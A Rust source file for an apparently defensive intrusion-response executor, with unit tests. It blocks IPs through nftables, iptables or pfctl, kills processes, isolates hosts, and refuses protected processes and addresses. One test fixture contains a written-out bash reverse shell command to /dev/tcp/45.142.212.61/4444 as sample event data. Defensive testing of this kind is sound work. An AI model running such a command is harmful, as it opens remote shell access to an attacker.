use std::collections::HashSet;
use std::net::IpAddr;
use std::path::Path;
use std::process::Command;
use std::sync::Arc;
use std::time::Instant;

use crate::protocol::{ActionResult, ExecutionReport, ResponseAction, ResponsePlan, SensorEvent};
use crate::unban::BanManager;

pub const FAST_PATH_THRESHOLD: i32 = 80;

const PROTECTED_PROCESSES: &[&str] = &[
    "init",
    "systemd",
    "launchd",
    "kernel_task",
    "sshd",
    "nginx",
    "httpd",
    "apache2",
    "postgres",
    "mysqld",
    "dockerd",
    "containerd",
    "syslogd",
    "rsyslogd",
    "auditd",
    "cron",
    "crond",
    "windowserver",
    "loginwindow",
    "ollama",
    "sentinel-sensor",
    "sentinel-agent",
];

const PROTECTED_IPS: &[&str] = &[
    "127.0.0.1",
    "::1",
    "0.0.0.0",
    "10.0.0.1",
    "10.0.0.2",
    "10.0.0.10",
    "10.0.0.20",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EnforcementBackend {
    Simulation,
    LinuxNftables,
    LinuxIptables,
    MacOsPfctl,
}

impl EnforcementBackend {
    pub fn from_str_arg(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "simulation" | "sim" => Ok(Self::Simulation),
            "auto" => Ok(Self::auto_detect()),
            "nftables" | "nft" => Ok(Self::LinuxNftables),
            "iptables" => Ok(Self::LinuxIptables),
            "pfctl" | "pf" => Ok(Self::MacOsPfctl),
            other => Err(format!(
                "unknown enforcement backend '{}'; expected simulation|auto|nftables|iptables|pfctl",
                other
            )),
        }
    }

    pub fn auto_detect() -> Self {
        if cfg!(target_os = "macos") {
            Self::MacOsPfctl
        } else if Path::new("/usr/sbin/nft").exists() || Path::new("/sbin/nft").exists() {
            Self::LinuxNftables
        } else if Path::new("/usr/sbin/iptables").exists() || Path::new("/sbin/iptables").exists() {
            Self::LinuxIptables
        } else {
            Self::Simulation
        }
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Simulation => "simulation",
            Self::LinuxNftables => "nftables",
            Self::LinuxIptables => "iptables",
            Self::MacOsPfctl => "pfctl",
        }
    }
}

pub fn system_runner() -> Arc<dyn CommandRunner> {
    Arc::new(SystemCommandRunner)
}

pub fn unblock_ip_with_runner(
    runner: &dyn CommandRunner,
    backend: EnforcementBackend,
    live_enforce: bool,
    ip: &str,
) -> Result<String, String> {
    let trimmed = ip.trim();
    let addr: IpAddr = trimmed
        .parse()
        .map_err(|_| format!("invalid IP address '{}'", ip))?;

    if !live_enforce || backend == EnforcementBackend::Simulation {
        return Ok(format!("SIMULATED: unban {}", trimmed));
    }

    match backend {
        EnforcementBackend::Simulation => unreachable!(),
        EnforcementBackend::LinuxNftables => {
            let set_name = if addr.is_ipv6() {
                "blocklist_v6"
            } else {
                "blocklist_v4"
            };
            let elem = format!("{{ {} }}", trimmed);
            let out = runner.run(
                "nft",
                &["delete", "element", "inet", "sentinel", set_name, &elem],
            )?;
            if out.success {
                Ok(format!("nftables: removed {} from inet sentinel/{}", trimmed, set_name))
            } else {
                Err(format!("nftables delete element failed: {}", out.stderr.trim()))
            }
        }
        EnforcementBackend::LinuxIptables => {
            let bin = if addr.is_ipv6() { "ip6tables" } else { "iptables" };
            let out = runner.run(bin, &["-D", "INPUT", "-s", trimmed, "-j", "DROP"])?;
            if out.success {
                Ok(format!("{}: removed DROP INPUT -s {}", bin, trimmed))
            } else {
                Err(format!("{} delete failed: {}", bin, out.stderr.trim()))
            }
        }
        EnforcementBackend::MacOsPfctl => {
            let out = runner.run("pfctl", &["-t", "sentinel_block", "-T", "delete", trimmed])?;
            if out.success {
                Ok(format!("pfctl: removed {} from table sentinel_block", trimmed))
            } else {
                Err(format!("pfctl delete failed: {}", out.stderr.trim()))
            }
        }
    }
}

#[derive(Debug, Clone)]
pub struct CmdOutput {
    pub success: bool,
    pub stdout: String,
    pub stderr: String,
}

pub trait CommandRunner: Send + Sync {
    fn run(&self, program: &str, args: &[&str]) -> Result<CmdOutput, String>;
}

struct SystemCommandRunner;

impl CommandRunner for SystemCommandRunner {
    fn run(&self, program: &str, args: &[&str]) -> Result<CmdOutput, String> {
        let out = Command::new(program)
            .args(args)
            .output()
            .map_err(|e| format!("exec {} {:?}: {}", program, args, e))?;
        Ok(CmdOutput {
            success: out.status.success(),
            stdout: String::from_utf8_lossy(&out.stdout).into_owned(),
            stderr: String::from_utf8_lossy(&out.stderr).into_owned(),
        })
    }
}

/// Executes ResponsePlan and Fast-Path actions safely in simulation or live OS enforcement mode.
pub struct Executor {
    simulation: bool,
    backend: EnforcementBackend,
    live_enforce: bool,
    runner: Arc<dyn CommandRunner>,
    ban_manager: Option<Arc<BanManager>>,
    blocked_ips: HashSet<String>,
    terminated_pids: HashSet<u32>,
}

impl Executor {
    #[allow(dead_code)]
    pub fn new(simulation: bool) -> Self {
        Self {
            simulation,
            backend: EnforcementBackend::Simulation,
            live_enforce: !simulation,
            runner: system_runner(),
            ban_manager: None,
            blocked_ips: HashSet::new(),
            terminated_pids: HashSet::new(),
        }
    }

    pub fn with_backend(backend: EnforcementBackend, live_enforce: bool) -> Self {
        let effective_live = live_enforce && backend != EnforcementBackend::Simulation;
        Self {
            simulation: !effective_live,
            backend: if effective_live {
                backend
            } else {
                EnforcementBackend::Simulation
            },
            live_enforce: effective_live,
            runner: system_runner(),
            ban_manager: None,
            blocked_ips: HashSet::new(),
            terminated_pids: HashSet::new(),
        }
    }

    pub fn set_ban_manager(&mut self, mgr: Arc<BanManager>) {
        self.ban_manager = Some(mgr);
    }

    #[cfg(test)]
    fn with_runner(
        backend: EnforcementBackend,
        live_enforce: bool,
        runner: Arc<dyn CommandRunner>,
    ) -> Self {
        let effective_live = live_enforce && backend != EnforcementBackend::Simulation;
        Self {
            simulation: !effective_live,
            backend,
            live_enforce: effective_live,
            runner,
            ban_manager: None,
            blocked_ips: HashSet::new(),
            terminated_pids: HashSet::new(),
        }
    }

    /// Executes immediate sub-millisecond reflex containment for high-severity events (`triage_score >= 80`).
    pub fn apply_fast_path(&mut self, evt: &mut SensorEvent) -> bool {
        if evt.triage_score < FAST_PATH_THRESHOLD {
            return false;
        }

        let start = Instant::now();
        let mut results = Vec::with_capacity(2);

        if let Some(proc) = &evt.process {
            if proc.pid > 1 && !is_protected_process(&proc.name) {
                let act_start = Instant::now();
                let (status, detail, verified) =
                    self.exec_kill_process(proc.pid as i32, &proc.name, &proc.name, self.simulation);
                results.push(ActionResult {
                    action_id: format!("fp-{}-kill", evt.event_id),
                    action_type: "kill_process".to_owned(),
                    target: proc.name.clone(),
                    status,
                    detail,
                    verified,
                    exec_latency_us: act_start.elapsed().as_micros().max(1) as u64,
                });
            }
        }

        if evt.source_ip.parse::<IpAddr>().is_ok() && !is_protected_ip(&evt.source_ip) {
            let act_start = Instant::now();
            let (status, detail, verified) = self.exec_block_ip(&evt.source_ip, self.simulation);
            results.push(ActionResult {
                action_id: format!("fp-{}-block", evt.event_id),
                action_type: "block_ip".to_owned(),
                target: evt.source_ip.clone(),
                status,
                detail,
                verified,
                exec_latency_us: act_start.elapsed().as_micros().max(1) as u64,
            });
        }

        evt.fast_path_latency_us = start.elapsed().as_micros().max(1) as u64;
        evt.fast_path_applied = results.iter().any(|r| r.verified);
        evt.fast_path_actions = results;
        evt.fast_path_applied
    }

    pub fn execute_plan(&mut self, plan: &ResponsePlan) -> ExecutionReport {
        let total_start = Instant::now();
        let mut results = Vec::with_capacity(plan.actions.len());

        for action in &plan.actions {
            results.push(self.execute_one(action));
        }

        ExecutionReport {
            event_id: plan.event_id.clone(),
            mode: if self.simulation {
                "simulation".to_owned()
            } else {
                "live".to_owned()
            },
            results,
            total_exec_latency_us: total_start.elapsed().as_micros().max(1) as u64,
        }
    }

    fn execute_one(&mut self, action: &ResponseAction) -> ActionResult {
        let start = Instant::now();
        let sim = self.simulation || action.dry_run || !self.live_enforce;

        let (status, detail, verified) = match action.action_type.as_str() {
            "block_ip" => self.exec_block_ip(&action.target, sim),
            "kill_process" => {
                self.exec_kill_process(action.pid, &action.process_name, &action.target, sim)
            }
            "isolate_host" => self.exec_isolate_host(&action.target, sim),
            "alert_only" => (
                "logged".to_owned(),
                format!("SOC alert emitted for target={}: {}", action.target, action.reason),
                true,
            ),
            "no_action" => (
                "skipped".to_owned(),
                format!("No remediation required ({})", action.reason),
                true,
            ),
            other => (
                "rejected".to_owned(),
                format!("Unknown action type '{}'", other),
                false,
            ),
        };

        ActionResult {
            action_id: action.action_id.clone(),
            action_type: action.action_type.clone(),
            target: action.target.clone(),
            status,
            detail,
            verified,
            exec_latency_us: start.elapsed().as_micros().max(1) as u64,
        }
    }

    fn exec_block_ip(&mut self, ip: &str, sim: bool) -> (String, String, bool) {
        let trimmed = ip.trim();
        let Ok(addr) = trimmed.parse::<IpAddr>() else {
            return (
                "refused_invalid_ip".to_owned(),
                format!("Invalid IP address '{}'", ip),
                false,
            );
        };
        if is_protected_ip(trimmed) {
            return (
                "refused_by_sensor_guardrail".to_owned(),
                format!("Sensor defense-in-depth refused blocking protected IP {}", trimmed),
                false,
            );
        }

        if sim || self.backend == EnforcementBackend::Simulation {
            self.blocked_ips.insert(trimmed.to_owned());
            let verified = self.blocked_ips.contains(trimmed);
            if verified {
                if let Some(mgr) = &self.ban_manager {
                    mgr.record_ban(trimmed);
                }
            }
            return (
                "simulated".to_owned(),
                format!("SIMULATED: pfctl -t sentinel_block -T add {}", trimmed),
                verified,
            );
        }

        let res = match self.backend {
            EnforcementBackend::Simulation => unreachable!(),
            EnforcementBackend::LinuxNftables => self.nftables_block_ip(trimmed, addr.is_ipv6()),
            EnforcementBackend::LinuxIptables => self.iptables_block_ip(trimmed, addr.is_ipv6()),
            EnforcementBackend::MacOsPfctl => self.pfctl_block_ip(trimmed),
        };
        if res.2 {
            if let Some(mgr) = &self.ban_manager {
                mgr.record_ban(trimmed);
            }
        }
        res
    }

    fn nftables_block_ip(&mut self, ip: &str, is_v6: bool) -> (String, String, bool) {
        let (set_name, addr_type, meta_nf) = if is_v6 {
            ("blocklist_v6", "ipv6_addr", "ip6")
        } else {
            ("blocklist_v4", "ipv4_addr", "ip")
        };
        let _ = self.runner.run("nft", &["add", "table", "inet", "sentinel"]);
        let set_spec = format!("{{ type {}; flags interval; }}", addr_type);
        let _ = self.runner.run(
            "nft",
            &["add", "set", "inet", "sentinel", set_name, &set_spec],
        );
        let _ = self.runner.run(
            "nft",
            &[
                "add",
                "chain",
                "inet",
                "sentinel",
                "input",
                "{ type filter hook input priority 0; policy accept; }",
            ],
        );
        let set_ref = format!("@{}", set_name);
        let _ = self.runner.run(
            "nft",
            &["add", "rule", "inet", "sentinel", "input", meta_nf, "saddr", &set_ref, "drop"],
        );

        let elem = format!("{{ {} }}", ip);
        match self.runner.run(
            "nft",
            &["add", "element", "inet", "sentinel", set_name, &elem],
        ) {
            Ok(out) if out.success => {
                let verified = self
                    .runner
                    .run("nft", &["get", "element", "inet", "sentinel", set_name, &elem])
                    .map(|v| v.success)
                    .unwrap_or(false);
                if verified {
                    self.blocked_ips.insert(ip.to_owned());
                }
                (
                    "enforced".to_owned(),
                    format!("nftables: added {} to inet sentinel/{}", ip, set_name),
                    verified,
                )
            }
            Ok(out) => (
                "failed".to_owned(),
                format!("nftables add element failed: {}", out.stderr.trim()),
                false,
            ),
            Err(e) => ("failed".to_owned(), e, false),
        }
    }

    fn iptables_block_ip(&mut self, ip: &str, is_v6: bool) -> (String, String, bool) {
        let bin = if is_v6 { "ip6tables" } else { "iptables" };
        let exists = self
            .runner
            .run(bin, &["-C", "INPUT", "-s", ip, "-j", "DROP"])
            .map(|o| o.success)
            .unwrap_or(false);
        if !exists {
            match self.runner.run(bin, &["-I", "INPUT", "1", "-s", ip, "-j", "DROP"]) {
                Ok(out) if !out.success => {
                    return (
                        "failed".to_owned(),
                        format!("{} insert failed: {}", bin, out.stderr.trim()),
                        false,
                    );
                }
                Err(e) => return ("failed".to_owned(), e, false),
                Ok(_) => {}
            }
        }
        let verified = self
            .runner
            .run(bin, &["-C", "INPUT", "-s", ip, "-j", "DROP"])
            .map(|o| o.success)
            .unwrap_or(false);
        if verified {
            self.blocked_ips.insert(ip.to_owned());
        }
        (
            "enforced".to_owned(),
            format!("{}: DROP INPUT -s {}", bin, ip),
            verified,
        )
    }

    fn pfctl_block_ip(&mut self, ip: &str) -> (String, String, bool) {
        match self.runner.run("pfctl", &["-t", "sentinel_block", "-T", "add", ip]) {
            Ok(out) if out.success => {
                let verified = self
                    .runner
                    .run("pfctl", &["-t", "sentinel_block", "-T", "show"])
                    .map(|s| s.success && s.stdout.lines().any(|line| line.trim() == ip))
                    .unwrap_or(false);
                if verified {
                    self.blocked_ips.insert(ip.to_owned());
                }
                (
                    "enforced".to_owned(),
                    format!("pfctl: added {} to table sentinel_block", ip),
                    verified,
                )
            }
            Ok(out) => (
                "failed".to_owned(),
                format!("pfctl add failed: {}", out.stderr.trim()),
                false,
            ),
            Err(e) => ("failed".to_owned(), e, false),
        }
    }

    fn exec_kill_process(
        &mut self,
        pid: i32,
        process_name: &str,
        target: &str,
        sim: bool,
    ) -> (String, String, bool) {
        if pid <= 1 || pid as u32 == std::process::id() {
            return (
                "refused_by_sensor_guardrail".to_owned(),
                format!("Sensor defense-in-depth refused unsafe PID {}", pid),
                false,
            );
        }
        if is_protected_process(process_name) || is_protected_process(target) {
            return (
                "refused_by_sensor_guardrail".to_owned(),
                format!(
                    "Sensor defense-in-depth refused killing protected process {}",
                    process_name
                ),
                false,
            );
        }

        let pid_u32 = pid as u32;
        if sim || self.backend == EnforcementBackend::Simulation {
            self.terminated_pids.insert(pid_u32);
            let verified = self.terminated_pids.contains(&pid_u32);
            return (
                "simulated".to_owned(),
                format!("SIMULATED: kill -9 {} ({})", pid_u32, process_name),
                verified,
            );
        }

        let pid_str = pid_u32.to_string();
        match self.runner.run("/bin/kill", &["-9", &pid_str]) {
            Ok(out) if out.success => {
                let still_alive = self
                    .runner
                    .run("/bin/kill", &["-0", &pid_str])
                    .map(|o| o.success)
                    .unwrap_or(false);
                let verified = !still_alive;
                if verified {
                    self.terminated_pids.insert(pid_u32);
                }
                (
                    "enforced".to_owned(),
                    format!("kill -9 {} ({})", pid_u32, process_name),
                    verified,
                )
            }
            Ok(out) => (
                "failed".to_owned(),
                format!("kill -9 {} failed: {}", pid_u32, out.stderr.trim()),
                false,
            ),
            Err(e) => ("failed".to_owned(), e, false),
        }
    }

    fn exec_isolate_host(&self, target: &str, sim: bool) -> (String, String, bool) {
        if sim || self.backend == EnforcementBackend::Simulation {
            return (
                "simulated".to_owned(),
                format!("SIMULATED quarantine preserving management subnet for {}", target),
                true,
            );
        }

        match self.backend {
            EnforcementBackend::Simulation => unreachable!(),
            EnforcementBackend::LinuxNftables => {
                let _ = self.runner.run("nft", &["add", "table", "inet", "sentinel"]);
                let _ = self.runner.run(
                    "nft",
                    &[
                        "add",
                        "chain",
                        "inet",
                        "sentinel",
                        "isolate",
                        "{ type filter hook input priority -10; policy accept; }",
                    ],
                );
                let _ = self.runner.run(
                    "nft",
                    &["add", "rule", "inet", "sentinel", "isolate", "iifname", "lo", "accept"],
                );
                let _ = self.runner.run(
                    "nft",
                    &["add", "rule", "inet", "sentinel", "isolate", "ip", "saddr", "10.0.0.0/24", "accept"],
                );
                match self
                    .runner
                    .run("nft", &["add", "rule", "inet", "sentinel", "isolate", "drop"])
                {
                    Ok(out) if out.success => (
                        "enforced".to_owned(),
                        format!("nftables: host isolated (preserving lo and 10.0.0.0/24) target={}", target),
                        true,
                    ),
                    Ok(out) => ("failed".to_owned(), out.stderr, false),
                    Err(e) => ("failed".to_owned(), e, false),
                }
            }
            EnforcementBackend::LinuxIptables => {
                let _ = self.runner.run("iptables", &["-I", "INPUT", "1", "-i", "lo", "-j", "ACCEPT"]);
                let _ = self.runner.run(
                    "iptables",
                    &["-I", "INPUT", "2", "-s", "10.0.0.0/24", "-j", "ACCEPT"],
                );
                match self.runner.run("iptables", &["-A", "INPUT", "-j", "DROP"]) {
                    Ok(out) if out.success => (
                        "enforced".to_owned(),
                        format!("iptables: host isolated (preserving lo and 10.0.0.0/24) target={}", target),
                        true,
                    ),
                    Ok(out) => ("failed".to_owned(), out.stderr, false),
                    Err(e) => ("failed".to_owned(), e, false),
                }
            }
            EnforcementBackend::MacOsPfctl => {
                match self
                    .runner
                    .run("pfctl", &["-a", "com.sentinel/isolate", "-t", "sentinel_isolate", "-T", "add", target])
                {
                    Ok(out) if out.success => (
                        "enforced".to_owned(),
                        format!("pfctl: added {} to com.sentinel/isolate", target),
                        true,
                    ),
                    Ok(out) => ("failed".to_owned(), out.stderr, false),
                    Err(e) => ("failed".to_owned(), e, false),
                }
            }
        }
    }
}

fn is_protected_process(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }
    let base = Path::new(trimmed)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(trimmed);
    PROTECTED_PROCESSES
        .iter()
        .any(|p| p.eq_ignore_ascii_case(base))
}

fn is_protected_ip(ip: &str) -> bool {
    let trimmed = ip.trim();
    if PROTECTED_IPS.iter().any(|p| p.eq_ignore_ascii_case(trimmed)) {
        return true;
    }
    if let Ok(addr) = trimmed.parse::<IpAddr>() {
        if addr.is_loopback() || addr.is_unspecified() || addr.is_multicast() {
            return true;
        }
        match addr {
            IpAddr::V4(v4) => return v4.is_link_local(),
            IpAddr::V6(v6) => return v6.is_unicast_link_local(),
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::protocol::{EventMetrics, LatencyMetrics, ProcessInfo};
    use std::sync::{Arc, Mutex};

    #[derive(Clone)]
    struct MockRunner {
        calls: Arc<Mutex<Vec<(String, Vec<String>)>>>,
        responder: Arc<dyn Fn(&str, &[&str]) -> CmdOutput + Send + Sync>,
    }

    impl MockRunner {
        fn new<F>(f: F) -> Self
        where
            F: Fn(&str, &[&str]) -> CmdOutput + Send + Sync + 'static,
        {
            Self {
                calls: Arc::new(Mutex::new(Vec::new())),
                responder: Arc::new(f),
            }
        }

        fn recorded(&self) -> Vec<(String, Vec<String>)> {
            self.calls.lock().unwrap().clone()
        }
    }

    impl CommandRunner for MockRunner {
        fn run(&self, program: &str, args: &[&str]) -> Result<CmdOutput, String> {
            self.calls.lock().unwrap().push((
                program.to_owned(),
                args.iter().map(|s| (*s).to_owned()).collect(),
            ));
            Ok((self.responder)(program, args))
        }
    }

    #[test]
    fn sensor_guardrail_refuses_sshd_and_loopback() {
        let mut exec = Executor::new(true);
        let plan = ResponsePlan {
            event_id: "evt-test".to_owned(),
            verdict: "malicious".to_owned(),
            confidence: 0.95,
            severity: "critical".to_owned(),
            mitre_tactic: "Test".to_owned(),
            reasoning: "Test".to_owned(),
            actions: vec![
                ResponseAction {
                    action_id: "a1".to_owned(),
                    action_type: "kill_process".to_owned(),
                    target: "sshd".to_owned(),
                    pid: 1024,
                    process_name: "sshd".to_owned(),
                    reason: "bad".to_owned(),
                    dry_run: true,
                },
                ResponseAction {
                    action_id: "a2".to_owned(),
                    action_type: "block_ip".to_owned(),
                    target: "127.0.0.1".to_owned(),
                    pid: 0,
                    process_name: String::new(),
                    reason: "bad".to_owned(),
                    dry_run: true,
                },
                ResponseAction {
                    action_id: "a3".to_owned(),
                    action_type: "kill_process".to_owned(),
                    target: "ollama".to_owned(),
                    pid: 9999,
                    process_name: "ollama".to_owned(),
                    reason: "bad".to_owned(),
                    dry_run: true,
                },
            ],
            guardrail_notes: vec![],
            latency: LatencyMetrics::default(),
        };

        let report = exec.execute_plan(&plan);
        assert_eq!(report.results.len(), 3);
        assert_eq!(report.results[0].status, "refused_by_sensor_guardrail");
        assert_eq!(report.results[1].status, "refused_by_sensor_guardrail");
        assert_eq!(report.results[2].status, "refused_by_sensor_guardrail");
    }

    #[test]
    fn fast_path_contains_critical_event_and_skips_low_score() {
        let mut exec = Executor::new(true);

        let mut low = SensorEvent {
            event_id: "evt-low".to_owned(),
            timestamp_ns: 1,
            sensor_host: "mac".to_owned(),
            source: "auth_log".to_owned(),
            event_type: "admin_maintenance".to_owned(),
            severity_hint: "medium".to_owned(),
            triage_score: 35,
            triage_reasons: vec![],
            triage_latency_us: 1,
            source_ip: "10.0.0.10".to_owned(),
            dest_ip: "10.0.1.15".to_owned(),
            dest_port: 22,
            process: None,
            raw_summary: "rsync".to_owned(),
            metrics: EventMetrics::default(),
            fast_path_applied: false,
            fast_path_actions: vec![],
            fast_path_latency_us: 0,
        };
        assert!(!exec.apply_fast_path(&mut low));
        assert!(low.fast_path_actions.is_empty());

        let mut critical = SensorEvent {
            event_id: "evt-crit".to_owned(),
            timestamp_ns: 2,
            sensor_host: "mac".to_owned(),
            source: "proc_exec".to_owned(),
            event_type: "reverse_shell".to_owned(),
            severity_hint: "critical".to_owned(),
            triage_score: 135,
            triage_reasons: vec!["reverse_shell_signature".to_owned()],
            triage_latency_us: 1,
            source_ip: "45.142.212.61".to_owned(),
            dest_ip: "10.0.1.20".to_owned(),
            dest_port: 4444,
            process: Some(ProcessInfo {
                pid: 6390,
                ppid: 2104,
                name: "bash".to_owned(),
                exe: "/bin/bash".to_owned(),
                cmdline: "/bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1".to_owned(),
                user: "www-data".to_owned(),
                parent_name: "nginx".to_owned(),
            }),
            raw_summary: "rev".to_owned(),
            metrics: EventMetrics::default(),
            fast_path_applied: false,
            fast_path_actions: vec![],
            fast_path_latency_us: 0,
        };
        assert!(exec.apply_fast_path(&mut critical));
        assert!(critical.fast_path_applied);
        assert_eq!(critical.fast_path_actions.len(), 2);
        assert!(critical.fast_path_actions.iter().all(|a| a.verified));
    }

    #[test]
    fn nftables_backend_blocks_and_verifies_ip() {
        let runner = MockRunner::new(|_, _| CmdOutput {
            success: true,
            stdout: String::new(),
            stderr: String::new(),
        });
        let mut exec = Executor::with_runner(
            EnforcementBackend::LinuxNftables,
            true,
            Arc::new(runner.clone()),
        );

        let plan = ResponsePlan {
            event_id: "evt-nft".to_owned(),
            verdict: "malicious".to_owned(),
            confidence: 0.98,
            severity: "critical".to_owned(),
            mitre_tactic: "C2".to_owned(),
            reasoning: "test".to_owned(),
            actions: vec![ResponseAction {
                action_id: "a1".to_owned(),
                action_type: "block_ip".to_owned(),
                target: "185.220.101.42".to_owned(),
                pid: 0,
                process_name: String::new(),
                reason: "drop".to_owned(),
                dry_run: false,
            }],
            guardrail_notes: vec![],
            latency: LatencyMetrics::default(),
        };

        let report = exec.execute_plan(&plan);
        assert_eq!(report.mode, "live");
        assert_eq!(report.results[0].status, "enforced");
        assert!(report.results[0].verified);
        let calls = runner.recorded();
        assert!(calls.iter().any(|(p, a)| p == "nft" && a.contains(&"blocklist_v4".to_owned()) && a.contains(&"add".to_owned())));
        assert!(calls.iter().any(|(p, a)| p == "nft" && a.first().map(String::as_str) == Some("get")));
    }

    #[test]
    fn iptables_backend_is_idempotent_and_verifies() {
        let inserted = Arc::new(Mutex::new(false));
        let ins_flag = inserted.clone();
        let runner = MockRunner::new(move |_, args| {
            if args.first() == Some(&"-C") {
                return CmdOutput {
                    success: *ins_flag.lock().unwrap(),
                    stdout: String::new(),
                    stderr: String::new(),
                };
            }
            if args.first() == Some(&"-I") {
                *ins_flag.lock().unwrap() = true;
            }
            CmdOutput {
                success: true,
                stdout: String::new(),
                stderr: String::new(),
            }
        });
        let mut exec = Executor::with_runner(
            EnforcementBackend::LinuxIptables,
            true,
            Arc::new(runner.clone()),
        );
        let plan = ResponsePlan {
            event_id: "evt-ipt".to_owned(),
            verdict: "malicious".to_owned(),
            confidence: 0.95,
            severity: "high".to_owned(),
            mitre_tactic: "Discovery".to_owned(),
            reasoning: "scan".to_owned(),
            actions: vec![ResponseAction {
                action_id: "a1".to_owned(),
                action_type: "block_ip".to_owned(),
                target: "45.142.212.61".to_owned(),
                pid: 0,
                process_name: String::new(),
                reason: "drop".to_owned(),
                dry_run: false,
            }],
            guardrail_notes: vec![],
            latency: LatencyMetrics::default(),
        };
        let report = exec.execute_plan(&plan);
        assert_eq!(report.results[0].status, "enforced");
        assert!(report.results[0].verified);
        assert!(runner.recorded().iter().any(|(p, a)| p == "iptables" && a[0] == "-I"));
    }

    #[test]
    fn pfctl_backend_blocks_and_verifies_ip() {
        let runner = MockRunner::new(|_, args| {
            if args.contains(&"show") {
                return CmdOutput {
                    success: true,
                    stdout: "  185.220.101.42 \n".to_owned(),
                    stderr: String::new(),
                };
            }
            CmdOutput {
                success: true,
                stdout: String::new(),
                stderr: String::new(),
            }
        });
        let mut exec =
            Executor::with_runner(EnforcementBackend::MacOsPfctl, true, Arc::new(runner));
        let plan = ResponsePlan {
            event_id: "evt-pf".to_owned(),
            verdict: "malicious".to_owned(),
            confidence: 0.95,
            severity: "high".to_owned(),
            mitre_tactic: "Credential Access".to_owned(),
            reasoning: "bf".to_owned(),
            actions: vec![ResponseAction {
                action_id: "a1".to_owned(),
                action_type: "block_ip".to_owned(),
                target: "185.220.101.42".to_owned(),
                pid: 0,
                process_name: String::new(),
                reason: "drop".to_owned(),
                dry_run: false,
            }],
            guardrail_notes: vec![],
            latency: LatencyMetrics::default(),
        };
        let report = exec.execute_plan(&plan);
        assert_eq!(report.results[0].status, "enforced");
        assert!(report.results[0].verified);
    }

    #[test]
    fn live_backend_still_refuses_protected_processes_and_ips() {
        let runner = MockRunner::new(|_, _| {
            panic!("CommandRunner must NEVER be invoked for protected targets!");
        });
        let mut exec =
            Executor::with_runner(EnforcementBackend::LinuxNftables, true, Arc::new(runner));
        let plan = ResponsePlan {
            event_id: "evt-prot-live".to_owned(),
            verdict: "malicious".to_owned(),
            confidence: 0.99,
            severity: "critical".to_owned(),
            mitre_tactic: "Test".to_owned(),
            reasoning: "Test".to_owned(),
            actions: vec![
                ResponseAction {
                    action_id: "a1".to_owned(),
                    action_type: "kill_process".to_owned(),
                    target: "sshd".to_owned(),
                    pid: 1024,
                    process_name: "sshd".to_owned(),
                    reason: "bad".to_owned(),
                    dry_run: false,
                },
                ResponseAction {
                    action_id: "a2".to_owned(),
                    action_type: "block_ip".to_owned(),
                    target: "169.254.169.254".to_owned(),
                    pid: 0,
                    process_name: String::new(),
                    reason: "bad".to_owned(),
                    dry_run: false,
                },
            ],
            guardrail_notes: vec![],
            latency: LatencyMetrics::default(),
        };
        let report = exec.execute_plan(&plan);
        assert_eq!(report.results[0].status, "refused_by_sensor_guardrail");
        assert_eq!(report.results[1].status, "refused_by_sensor_guardrail");
    }
}
